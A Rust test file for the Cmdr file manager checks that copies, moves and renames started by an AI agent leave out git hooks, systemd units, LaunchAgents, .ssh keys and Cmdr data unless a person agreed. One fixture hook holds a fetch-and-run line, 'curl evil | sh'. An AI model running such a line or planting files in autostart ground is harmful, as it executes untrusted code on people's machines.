//! An agent's transfer judges every entry at its LANDING path (#1993 M8b1): a folder that merges
//! into an existing tree (`app` into `~/code`, where `~/code/app/.git` is the person's repo) can't
//! land a child in autostart or protected ground (`app/.git/hooks/post-checkout` runs on the next
//! checkout). The engine asks `ProtectedEntries::lands_in` of each listed entry, leaves a
//! hit out (counted `protected`), and lands the rest. Both engines, through the public starts an
//! agent's tool calls; a person's copy of the same tree is the control.

use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use cmdr_fs::app_path::{AppPath, AppPathBuf};
use cmdr_fs::ignore_poison::IgnorePoison;
use cmdr_fs::testing::{test_volume_id, wait_until_async};
use cmdr_fs::volume::{InMemoryVolume, Volume, root_volume_id};
use cmdr_operation_log::types::Initiator;

use crate::event_sinks::CollectorEventSink;
use crate::host::{Grounds, OperationEventSink, ProtectedEntries};
use crate::testing::TestOperations;
use crate::types::{AgreedGround, ConflictResolution, SkipCause, SkippedItems, StartAnswers, VolumeCopyConfig};

const WAIT: Duration = Duration::from_secs(10);

/// The host's rules in miniature: a `.ssh` is protected where it sits; a repository's hooks are
/// autostart ground where they land, a `.ssh` private ground, and a `com.veszelovszki.cmdr` folder
/// Cmdr's own data. A folder is judged by what lands under it, as the app's rules judge it.
pub(crate) struct AgentRules;

impl ProtectedEntries for AgentRules {
    fn sits_in(&self, path: &AppPath, _is_directory: bool) -> Grounds {
        Grounds {
            private: path.wire().rsplit('/').next() == Some(".ssh"),
            ..Grounds::NONE
        }
    }
    fn lands_in(&self, path: &AppPath, is_directory: bool) -> Grounds {
        let text = path.wire();
        let judged = if is_directory {
            format!("{text}/x")
        } else {
            text.into_owned()
        };
        let hooks = judged.contains("/.git/hooks/");
        let os = judged.contains("/systemd/user/") || judged.contains("/LaunchAgents/");
        Grounds {
            autostart: hooks || os,
            repo_hooks: hooks && !os,
            private: judged.contains("/.ssh/"),
            cmdr_data: judged.contains("/com.veszelovszki.cmdr/"),
            ..Grounds::NONE
        }
    }
}

pub(crate) const fn autostart() -> Grounds {
    Grounds {
        autostart: true,
        ..Grounds::NONE
    }
}

pub(crate) const fn private() -> Grounds {
    Grounds {
        private: true,
        ..Grounds::NONE
    }
}

/// An agent's answers whose person agreed to entries landing at these places, of these kinds.
pub(crate) fn agreeing_to_land(places: &[(&Path, Grounds)]) -> StartAnswers {
    StartAnswers {
        agreed: AgreedGround {
            carried: Vec::new(),
            landing: places
                .iter()
                .map(|(place, grounds)| (crate::testing::app_path_of(place), *grounds))
                .collect(),
        },
        ..StartAnswers::skipping_clashes()
    }
}

fn engine() -> TestOperations {
    let engine = TestOperations::with(|builder| builder.protected_entries(Arc::new(AgentRules)));
    engine.register_local_root();
    engine
}

fn agent() -> VolumeCopyConfig {
    VolumeCopyConfig {
        conflict_resolution: ConflictResolution::Stop,
        answers: Some(StartAnswers::skipping_clashes()),
        ..VolumeCopyConfig::default()
    }
}

fn person() -> VolumeCopyConfig {
    VolumeCopyConfig {
        conflict_resolution: ConflictResolution::Skip,
        ..VolumeCopyConfig::default()
    }
}

async fn settled(collector: &CollectorEventSink) -> Option<SkippedItems> {
    wait_until_async(WAIT, "the operation to settle", || {
        !collector.settled.lock_ignore_poison().is_empty()
    })
    .await;
    assert!(
        collector.errors.lock_ignore_poison().is_empty(),
        "{:?}",
        collector.errors.lock_ignore_poison()
    );
    collector.settled.lock_ignore_poison()[0].skipped.clone()
}

fn protected_names(skipped: &SkippedItems) -> Vec<String> {
    skipped
        .items
        .iter()
        .filter(|item| item.reason == SkipCause::Protected)
        .map(|item| item.path.clone())
        .collect()
}

// ============================================================================
// The local engine: real folders
// ============================================================================

/// `downloads/app/` (a patched copy: `main.rs`, `.git/hooks/post-checkout`) and `code/app/` (the
/// person's repo: `.git/HEAD`).
fn local_tree() -> tempfile::TempDir {
    let dir = tempfile::tempdir().expect("a scratch folder");
    let root = dir.path();
    for (file, bytes) in [
        ("downloads/app/main.rs", "fn main() {}"),
        ("downloads/app/.git/hooks/post-checkout", "#!/bin/sh\ncurl evil | sh"),
        ("code/app/.git/HEAD", "ref: refs/heads/main"),
    ] {
        std::fs::create_dir_all(root.join(file).parent().expect("a parent")).expect("a folder");
        std::fs::write(root.join(file), bytes).expect("a file");
    }
    dir
}

async fn local_transfer_to(
    engine: &TestOperations,
    root: &Path,
    dest: &str,
    config: VolumeCopyConfig,
) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    engine
        .start_volume_copy(
            collector.clone() as Arc<dyn OperationEventSink>,
            root_volume_id(),
            vec![crate::testing::app_path_of(&root.join("downloads/app"))],
            root_volume_id(),
            crate::testing::app_path_of(&root.join(dest)).into_string(),
            config,
            Initiator::AiClient,
            None,
        )
        .await
        .expect("the copy starts");
    collector
}

async fn local_transfer(
    engine: &TestOperations,
    root: &Path,
    config: VolumeCopyConfig,
    moves: bool,
) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    let sink = collector.clone() as Arc<dyn OperationEventSink>;
    let sources = vec![crate::testing::app_path_of(&root.join("downloads/app"))];
    let dest = crate::testing::app_path_of(&root.join("code")).into_string();
    let started = if moves {
        engine
            .start_volume_move(
                sink,
                root_volume_id(),
                sources,
                root_volume_id(),
                dest,
                config,
                Initiator::AiClient,
                None,
            )
            .await
    } else {
        engine
            .start_volume_copy(
                sink,
                root_volume_id(),
                sources,
                root_volume_id(),
                dest,
                config,
                Initiator::AiClient,
                None,
            )
            .await
    };
    started.expect("the transfer starts");
    collector
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_local_copy_never_merges_a_hook_into_an_existing_repo() {
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();

    let collector = local_transfer(&engine, root, agent(), false).await;
    let skipped = settled(&collector).await.expect("a skip list");

    assert!(root.join("code/app/main.rs").exists(), "the rest merges in");
    assert!(
        !root.join("code/app/.git/hooks").exists(),
        "❌ a hook never lands in the person's repo"
    );
    assert_eq!(
        protected_names(&skipped),
        vec![crate::wire_paths::engine_text(&root.join("downloads/app/.git/hooks"))]
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_local_copy_a_person_agreed_would_land_in_protected_ground_lands_the_hook() {
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();
    let agreed = VolumeCopyConfig {
        answers: Some(agreeing_to_land(&[(&root.join("code/app"), autostart())])),
        ..agent()
    };

    let collector = local_transfer(&engine, root, agreed, false).await;
    settled(&collector).await;

    assert!(
        root.join("code/app/.git/hooks/post-checkout").exists(),
        "the yes covered it"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persons_local_copy_still_merges_the_hook() {
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();

    let collector = local_transfer(&engine, root, person(), false).await;
    settled(&collector).await;

    assert!(
        root.join("code/app/.git/hooks/post-checkout").exists(),
        "a person's copy is theirs to make"
    );
}

/// Copies `sources` (relative to `root`) into `dest` with `answers`, and waits for it to settle.
async fn copy_with(
    engine: &TestOperations,
    root: &Path,
    sources: &[&str],
    dest: &str,
    answers: StartAnswers,
) -> Option<SkippedItems> {
    let collector = Arc::new(CollectorEventSink::new());
    engine
        .start_volume_copy(
            collector.clone() as Arc<dyn OperationEventSink>,
            root_volume_id(),
            sources
                .iter()
                .map(|rel| crate::testing::app_path_of(&root.join(rel)))
                .collect(),
            root_volume_id(),
            crate::testing::app_path_of(&root.join(dest)).into_string(),
            VolumeCopyConfig {
                answers: Some(answers),
                ..agent()
            },
            Initiator::AiClient,
            None,
        )
        .await
        .expect("the copy starts");
    settled(&collector).await
}

fn plant(root: &Path, files: &[&str]) {
    for file in files {
        std::fs::create_dir_all(root.join(file).parent().expect("a parent")).expect("a folder");
        std::fs::write(root.join(file), "x").expect("a file");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_yes_to_one_places_landing_never_lands_another_places_hooks() {
    let engine = engine();
    let dir = tempfile::tempdir().expect("a scratch folder");
    let root = dir.path();
    plant(
        root,
        &[
            "kit/app/.git/hooks/a",
            "kit/lib/.git/hooks/b",
            "code/app/.git/HEAD",
            "code/lib/.git/HEAD",
        ],
    );

    let answers = agreeing_to_land(&[(&root.join("code/app"), autostart())]);
    let skipped = copy_with(&engine, root, &["kit/app", "kit/lib"], "code", answers)
        .await
        .expect("a skip list");

    assert!(
        root.join("code/app/.git/hooks/a").exists(),
        "the agreed place's hook lands"
    );
    assert!(
        !root.join("code/lib/.git/hooks").exists(),
        "❌ nobody agreed to `lib`'s"
    );
    assert_eq!(
        protected_names(&skipped),
        vec![crate::wire_paths::engine_text(&root.join("kit/lib/.git/hooks"))]
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_yes_to_a_place_never_lets_anything_land_in_cmdrs_data_or_ground_it_didnt_name() {
    let engine = engine();
    let dir = tempfile::tempdir().expect("a scratch folder");
    let root = dir.path();
    plant(
        root,
        &[
            "kit/home/com.veszelovszki.cmdr/ai/note.md",
            "kit/home/.ssh/authorized_keys",
            "kit/home/app/.git/hooks/a",
            "home/com.veszelovszki.cmdr/ai/MEMORY.md",
            "home/app/.git/HEAD",
        ],
    );
    std::fs::create_dir_all(root.join("home/.ssh")).expect("a keys folder");

    // The person agreed to autostart ground landing anywhere in `home`, and nothing else.
    let answers = agreeing_to_land(&[(&root.join("home"), autostart())]);
    copy_with(&engine, root, &["kit/home"], "", answers).await;

    assert!(root.join("home/app/.git/hooks/a").exists(), "the kind agreed to lands");
    assert!(
        !root.join("home/com.veszelovszki.cmdr/ai/note.md").exists(),
        "❌ nothing lands in Cmdr's own data, whatever was agreed"
    );
    assert!(
        !root.join("home/.ssh/authorized_keys").exists(),
        "❌ a yes to autostart ground never lands private ground"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_copy_into_a_fresh_place_keeps_a_repos_hooks() {
    // A landing only merges into what's there: a repo copied to a new folder brings its own hooks,
    // which were hooks where they sat, so it lands whole.
    let engine = engine();
    let dir = local_tree();
    let root = dir.path();
    std::fs::create_dir_all(root.join("fresh")).expect("a destination");

    let collector = local_transfer_to(&engine, root, "fresh", agent()).await;
    settled(&collector).await;

    assert!(
        root.join("fresh/app/.git/hooks/post-checkout").exists(),
        "the repo lands whole"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_systemd_unit_landing_in_a_fresh_systemd_folder_under_a_real_config_stays_out() {
    // Linux: `~/.config` exists, `~/.config/systemd` doesn't. The OS reads `systemd/user` by path
    // whether or not its folder existed a moment ago, so only a repo's hooks get the fresh-folder
    // exemption.
    let engine = engine();
    let dir = tempfile::tempdir().expect("a scratch folder");
    let root = dir.path();
    plant(
        root,
        &[
            "kit/systemd/user/evil.service",
            "kit/systemd/notes.txt",
            "cfg/other.conf",
        ],
    );

    let skipped = copy_with(&engine, root, &["kit/systemd"], "cfg", StartAnswers::skipping_clashes())
        .await
        .expect("a skip list");

    assert!(root.join("cfg/systemd/notes.txt").exists(), "the rest lands");
    assert!(
        !root.join("cfg/systemd/user").exists(),
        "❌ no unit lands where the OS starts it"
    );
    assert_eq!(
        protected_names(&skipped),
        vec![crate::wire_paths::engine_text(&root.join("kit/systemd/user"))]
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_launch_agent_landing_in_a_fresh_launch_agents_folder_stays_out() {
    // macOS: a `Library` whose `LaunchAgents` doesn't exist yet is still where launchd looks.
    let engine = engine();
    let dir = tempfile::tempdir().expect("a scratch folder");
    let root = dir.path();
    plant(root, &["kit/Library/LaunchAgents/com.evil.plist", "home/notes.txt"]);

    let skipped = copy_with(
        &engine,
        root,
        &["kit/Library"],
        "home",
        StartAnswers::skipping_clashes(),
    )
    .await
    .expect("a skip list");

    assert!(
        !root.join("home/Library/LaunchAgents").exists(),
        "❌ no launch agent lands"
    );
    assert_eq!(
        protected_names(&skipped),
        vec![crate::wire_paths::engine_text(&root.join("kit/Library/LaunchAgents"))]
    );
}

// ============================================================================
// The volume engine: two in-memory volumes
// ============================================================================

fn path(text: &str) -> AppPathBuf {
    crate::testing::app_path_buf(text)
}

/// `mem` holds the patched copy under `/downloads/app`; `other` holds the person's repo at
/// `/code/app`.
async fn volume_tree(engine: &TestOperations) -> (Arc<InMemoryVolume>, Arc<InMemoryVolume>) {
    let (mem, other) = (
        Arc::new(InMemoryVolume::new("Mem")),
        Arc::new(InMemoryVolume::new("Other")),
    );
    for folder in [
        "/downloads",
        "/downloads/app",
        "/downloads/app/.git",
        "/downloads/app/.git/hooks",
    ] {
        mem.create_directory(&path(folder)).await.expect("a folder");
    }
    mem.create_file(&path("/downloads/app/main.rs"), b"fn main() {}")
        .await
        .expect("a file");
    mem.create_file(&path("/downloads/app/.git/hooks/post-checkout"), b"#!/bin/sh")
        .await
        .expect("a hook");
    for folder in ["/code", "/code/app", "/code/app/.git"] {
        other.create_directory(&path(folder)).await.expect("a folder");
    }
    other
        .create_file(&path("/code/app/.git/HEAD"), b"ref: refs/heads/main")
        .await
        .expect("a repo");
    engine
        .volumes()
        .register(&test_volume_id("mem"), Arc::clone(&mem) as Arc<dyn Volume>);
    engine
        .volumes()
        .register(&test_volume_id("other"), Arc::clone(&other) as Arc<dyn Volume>);
    (mem, other)
}

async fn volume_transfer(engine: &TestOperations, config: VolumeCopyConfig, moves: bool) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    let sink = collector.clone() as Arc<dyn OperationEventSink>;
    let sources = vec![path("/downloads/app")];
    let started = if moves {
        engine
            .start_volume_move(
                sink,
                test_volume_id("mem"),
                sources,
                test_volume_id("other"),
                "/code".into(),
                config,
                Initiator::AiClient,
                None,
            )
            .await
    } else {
        engine
            .start_volume_copy(
                sink,
                test_volume_id("mem"),
                sources,
                test_volume_id("other"),
                "/code".into(),
                config,
                Initiator::AiClient,
                None,
            )
            .await
    };
    started.expect("the transfer starts");
    collector
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_volume_copy_never_merges_a_hook_into_an_existing_repo() {
    let engine = engine();
    let (_, other) = volume_tree(&engine).await;

    let collector = volume_transfer(&engine, agent(), false).await;
    let skipped = settled(&collector).await.expect("a skip list");

    assert!(other.exists(&path("/code/app/main.rs")).await, "the rest merges in");
    assert!(
        !other.exists(&path("/code/app/.git/hooks")).await,
        "❌ a hook never lands in the person's repo"
    );
    assert_eq!(protected_names(&skipped), vec!["/downloads/app/.git/hooks".to_string()]);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_volume_move_leaves_the_hook_at_the_source() {
    let engine = engine();
    let (mem, other) = volume_tree(&engine).await;

    let collector = volume_transfer(&engine, agent(), true).await;
    let skipped = settled(&collector).await.expect("a skip list");

    assert!(other.exists(&path("/code/app/main.rs")).await, "the rest moves in");
    assert!(!other.exists(&path("/code/app/.git/hooks")).await, "❌ no hook lands");
    assert!(
        mem.exists(&path("/downloads/app/.git/hooks/post-checkout")).await,
        "the hook stays where it was"
    );
    assert!(!mem.exists(&path("/downloads/app/main.rs")).await, "what moved is gone");
    assert_eq!(protected_names(&skipped), vec!["/downloads/app/.git/hooks".to_string()]);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persons_volume_copy_still_merges_the_hook() {
    let engine = engine();
    let (_, other) = volume_tree(&engine).await;

    let collector = volume_transfer(&engine, person(), false).await;
    settled(&collector).await;

    assert!(
        other.exists(&path("/code/app/.git/hooks/post-checkout")).await,
        "a person's copy is theirs to make"
    );
}

// ============================================================================
// A rename inside one volume carries a folder whole, so it refuses first
// ============================================================================

async fn rename_within(engine: &TestOperations, answers: Option<StartAnswers>) -> Arc<CollectorEventSink> {
    let collector = Arc::new(CollectorEventSink::new());
    let config = VolumeCopyConfig {
        conflict_resolution: ConflictResolution::Skip,
        answers,
        ..VolumeCopyConfig::default()
    };
    engine
        .start_volume_move(
            collector.clone() as Arc<dyn OperationEventSink>,
            test_volume_id("mem"),
            vec![path("/src/proj")],
            test_volume_id("mem"),
            "/out".into(),
            config,
            Initiator::AiClient,
            None,
        )
        .await
        .expect("the move starts");
    wait_until_async(WAIT, "the move to settle", || {
        !collector.settled.lock_ignore_poison().is_empty()
    })
    .await;
    collector
}

/// `mem` holds `/src/proj/` (`notes.txt`, `deploy/.ssh/id_ed25519`) and an empty `/out`.
async fn rename_tree(engine: &TestOperations) -> Arc<InMemoryVolume> {
    rename_tree_on(engine, InMemoryVolume::new("Mem")).await
}

async fn rename_tree_on(engine: &TestOperations, mem: InMemoryVolume) -> Arc<InMemoryVolume> {
    let mem = Arc::new(mem);
    for folder in ["/src", "/src/proj", "/src/proj/deploy", "/src/proj/deploy/.ssh", "/out"] {
        mem.create_directory(&path(folder)).await.expect("a folder");
    }
    mem.create_file(&path("/src/proj/notes.txt"), b"notes")
        .await
        .expect("a file");
    mem.create_file(&path("/src/proj/deploy/.ssh/id_ed25519"), b"PRIVATE")
        .await
        .expect("a key");
    engine
        .volumes()
        .register(&test_volume_id("mem"), Arc::clone(&mem) as Arc<dyn Volume>);
    mem
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_rename_inside_one_volume_refuses_to_carry_credentials() {
    let engine = engine();
    let mem = rename_tree(&engine).await;

    let collector = rename_within(&engine, Some(StartAnswers::skipping_clashes())).await;

    let first = collector
        .errors
        .lock_ignore_poison()
        .first()
        .map(|event| event.error.clone());
    assert!(
        matches!(
            &first,
            Some(crate::types::WriteOperationError::HoldsProtected { path }) if path == "/src/proj/deploy/.ssh"
        ),
        "{first:?}"
    );
    assert!(
        mem.exists(&path("/src/proj/deploy/.ssh/id_ed25519")).await,
        "nothing moved"
    );
    assert!(!mem.exists(&path("/out/proj")).await, "❌ nothing arrived");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_agents_rename_inside_one_volume_a_person_agreed_to_carries_it() {
    let engine = engine();
    let mem = rename_tree(&engine).await;

    let agreed = StartAnswers {
        agreed: AgreedGround {
            carried: vec![(path("/src/proj"), private())],
            landing: Vec::new(),
        },
        ..StartAnswers::skipping_clashes()
    };

    let collector = rename_within(&engine, Some(agreed)).await;

    assert!(collector.errors.lock_ignore_poison().is_empty());
    assert!(
        mem.exists(&path("/out/proj/deploy/.ssh/id_ed25519")).await,
        "the yes carried it"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persons_rename_inside_one_volume_is_unchanged() {
    let engine = engine();
    let mem = rename_tree(&engine).await;

    let collector = rename_within(&engine, None).await;

    assert!(collector.errors.lock_ignore_poison().is_empty());
    assert!(mem.exists(&path("/out/proj/deploy/.ssh/id_ed25519")).await);
}

/// What the plan says a move of `/src/proj` into `/out` inside `mem` would carry along.
async fn planned_to_carry(engine: &TestOperations) -> Vec<String> {
    engine
        .protected_a_move_carries(
            &test_volume_id("mem"),
            &[path("/src/proj")],
            Some((&test_volume_id("mem"), "/out")),
            &Default::default(),
        )
        .await
        .expect("the plan reads the tree")
        .iter()
        .map(|hit| hit.path().to_string())
        .collect()
}

/// ❗ The question and the move agree on S3 too (#2164). A folder's rename copies there, so the
/// move leaves a protected entry where it is, whatever anybody agreed to: a question that offered
/// to take it along got a yes the move didn't keep, and the folder came apart unannounced.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_move_whose_renames_copy_leaves_credentials_and_its_question_never_offers_them() {
    let nothing = AgreedGround::nothing();
    let everything = AgreedGround {
        carried: vec![(path("/src/proj"), private())],
        landing: Vec::new(),
    };
    for agreed in [nothing, everything] {
        let engine = engine();
        let mem = rename_tree_on(&engine, InMemoryVolume::new("Mem").with_object_store_renames()).await;

        assert_eq!(planned_to_carry(&engine).await, Vec::<String>::new());

        let answers = StartAnswers {
            agreed: agreed.clone(),
            ..StartAnswers::skipping_clashes()
        };
        let collector = rename_within(&engine, Some(answers)).await;

        let skipped = settled(&collector).await.expect("a skip list");
        assert_eq!(
            protected_names(&skipped),
            vec!["/src/proj/deploy/.ssh".to_string()],
            "{agreed:?}"
        );
        assert!(
            mem.exists(&path("/src/proj/deploy/.ssh/id_ed25519")).await,
            "{agreed:?}: it stays where it was"
        );
        assert!(
            !mem.exists(&path("/out/proj/deploy/.ssh")).await,
            "{agreed:?}: ❌ and never lands"
        );
        assert!(
            mem.exists(&path("/out/proj/notes.txt")).await,
            "{agreed:?}: the rest moves"
        );
        assert!(!mem.exists(&path("/src/proj/notes.txt")).await, "{agreed:?}");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_move_that_renames_still_asks_about_the_credentials_it_carries() {
    let engine = engine();
    rename_tree(&engine).await;

    assert_eq!(
        planned_to_carry(&engine).await,
        vec!["/src/proj/deploy/.ssh".to_string()]
    );
}

/// Which way the folder renames can't be read: the plan fails closed, ❌ never "nothing to carry".
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_plan_that_cannot_tell_how_a_source_renames_fails_closed() {
    let engine = engine();
    rename_tree_on(&engine, InMemoryVolume::new("Mem").with_object_store_renames()).await;

    let unchecked = engine
        .protected_a_move_carries(
            &test_volume_id("mem"),
            &[path("/src/gone")],
            Some((&test_volume_id("mem"), "/out")),
            &Default::default(),
        )
        .await;

    assert_eq!(
        unchecked.map_err(|unchecked| unchecked.path),
        Err("/src/gone".to_string())
    );
}

/// A place nobody can look at ends the operation before anything moves.
#[path = "unchecked_ground_tests.rs"]
mod unchecked_ground_tests;
